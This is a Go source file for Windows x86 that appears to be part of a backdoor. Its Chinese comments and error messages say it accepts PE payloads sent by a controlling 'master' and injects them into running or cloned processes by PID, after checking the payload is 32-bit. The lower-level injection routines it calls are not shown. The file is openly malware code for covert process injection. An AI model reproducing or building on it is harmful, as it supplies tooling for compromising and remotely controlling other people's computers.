//go:build windows && 386

package main

// 386 后门只支持 PE32 载荷（注入 x86 目标）；PE32+ 由 master 不应下发，若收到
// 则明确拒绝，避免误把 64 位载荷映射进 32 位地址空间。

import "fmt"

func injectPEPayload(pid int, peData []byte) error {
	machine, err := peMachine(peData)
	if err != nil {
		return err
	}
	if machine != peMachineI386 {
		return fmt.Errorf("32 位后门只能注入 PE32(x86) 载荷，收到 0x%04x", machine)
	}
	return injectPEPayload32(pid, peData)
}

func cloneAndInjectPE(templatePID int, peData []byte) error {
	machine, err := peMachine(peData)
	if err != nil {
		return err
	}
	if machine != peMachineI386 {
		return fmt.Errorf("32 位后门只能克隆注入 PE32(x86) 载荷，收到 0x%04x", machine)
	}
	return cloneAndInjectPE32(templatePID, peData)
}
